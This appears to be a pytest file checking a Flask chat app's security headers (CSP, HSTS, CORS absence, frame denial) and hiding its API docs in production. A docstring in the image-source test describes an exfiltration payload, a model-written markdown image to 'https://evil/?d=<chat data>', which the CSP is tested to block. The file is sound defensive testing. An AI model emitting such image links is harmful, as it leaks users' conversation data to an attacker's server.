"""Integration tests for the security headers added in app.py (S10)."""

import base64
import hashlib
from unittest.mock import patch

import pytest
from flask.testing import FlaskClient


class TestSecurityHeaders:
    """Every response carries the baseline security headers."""

    def test_baseline_headers_on_api_response(self, client: FlaskClient) -> None:
        response = client.get("/api/health")
        assert response.headers["X-Content-Type-Options"] == "nosniff"
        assert response.headers["X-Frame-Options"] == "DENY"
        assert response.headers["Referrer-Policy"] == "strict-origin-when-cross-origin"
        assert response.headers["Cross-Origin-Opener-Policy"] == "same-origin-allow-popups"
        assert "microphone=(self)" in response.headers["Permissions-Policy"]
        # geolocation=(self) - the app itself reads device location for the
        # location-sharing feature; embedded third-party content still cannot
        assert "geolocation=(self)" in response.headers["Permissions-Policy"]

    def test_no_cors_headers(self, client: FlaskClient) -> None:
        """The API is same-origin only - no Access-Control-Allow-Origin anywhere."""
        response = client.get("/api/health", headers={"Origin": "https://evil.example"})
        assert "Access-Control-Allow-Origin" not in response.headers

    def test_hsts_only_over_https(self, client: FlaskClient) -> None:
        plain = client.get("/api/health")
        assert "Strict-Transport-Security" not in plain.headers

        proxied = client.get("/api/health", headers={"X-Forwarded-Proto": "https"})
        assert "max-age=" in proxied.headers["Strict-Transport-Security"]

    def test_csp_in_production_mode(self, client: FlaskClient) -> None:
        from src.config import Config

        with patch.object(Config, "FLASK_ENV", "production"):
            response = client.get("/api/health")
        csp = response.headers["Content-Security-Policy"]
        assert "default-src 'self'" in csp
        assert "frame-ancestors 'none'" in csp
        assert "https://accounts.google.com" in csp

    def test_csp_allows_exactly_the_theme_script(self, client: FlaskClient) -> None:
        """The page sets its theme before anything paints: the one inline script."""
        from src.app import THEME_SCRIPT
        from src.config import Config

        with patch.object(Config, "FLASK_ENV", "production"):
            response = client.get("/api/health")
        digest = base64.b64encode(hashlib.sha256(THEME_SCRIPT.encode()).digest()).decode()
        csp = response.headers["Content-Security-Policy"]
        assert f"script-src 'self' 'sha256-{digest}' https://accounts.google.com" in csp

    def test_csp_allows_blob_media(self, client: FlaskClient) -> None:
        """Video attachments play from object URLs (the JWT rides a header, so a
        bare /api src cannot authenticate); default-src 'self' would block them."""
        from src.config import Config

        with patch.object(Config, "FLASK_ENV", "production"):
            response = client.get("/api/health")
        directives = [d.strip() for d in response.headers["Content-Security-Policy"].split(";")]
        assert "media-src 'self' blob:" in directives

    def test_csp_blocks_arbitrary_external_images(self, client: FlaskClient) -> None:
        """A model-written ![](https://evil/?d=<chat data>) must not load; only
        Google profile photos come from outside the app."""
        from src.config import Config

        with patch.object(Config, "FLASK_ENV", "production"):
            response = client.get("/api/health")
        directives = [d.strip() for d in response.headers["Content-Security-Policy"].split(";")]
        assert "img-src 'self' data: blob: https://*.googleusercontent.com" in directives

    def test_no_csp_in_development_mode(self, client: FlaskClient) -> None:
        from src.config import Config

        with patch.object(Config, "FLASK_ENV", "development"):
            response = client.get("/api/health")
        assert "Content-Security-Policy" not in response.headers


class TestApiDocsAreNotPublicInProduction:
    """S10: the docs UI and spec map the whole API for anyone who asks."""

    def _routes(self, monkeypatch: pytest.MonkeyPatch, env: str) -> set[str]:
        import src.app

        monkeypatch.setattr(src.app.Config, "FLASK_ENV", env)
        monkeypatch.setattr(src.app.Config, "validate", classmethod(lambda cls: []))
        return {rule.rule for rule in src.app.create_app().url_map.iter_rules()}

    def test_production_serves_no_docs(self, monkeypatch: pytest.MonkeyPatch) -> None:
        routes = self._routes(monkeypatch, "production")
        assert "/api/docs" not in routes
        assert "/api/openapi.json" not in routes

    def test_development_keeps_them(self, monkeypatch: pytest.MonkeyPatch) -> None:
        routes = self._routes(monkeypatch, "development")
        assert {"/api/docs", "/api/openapi.json"} <= routes
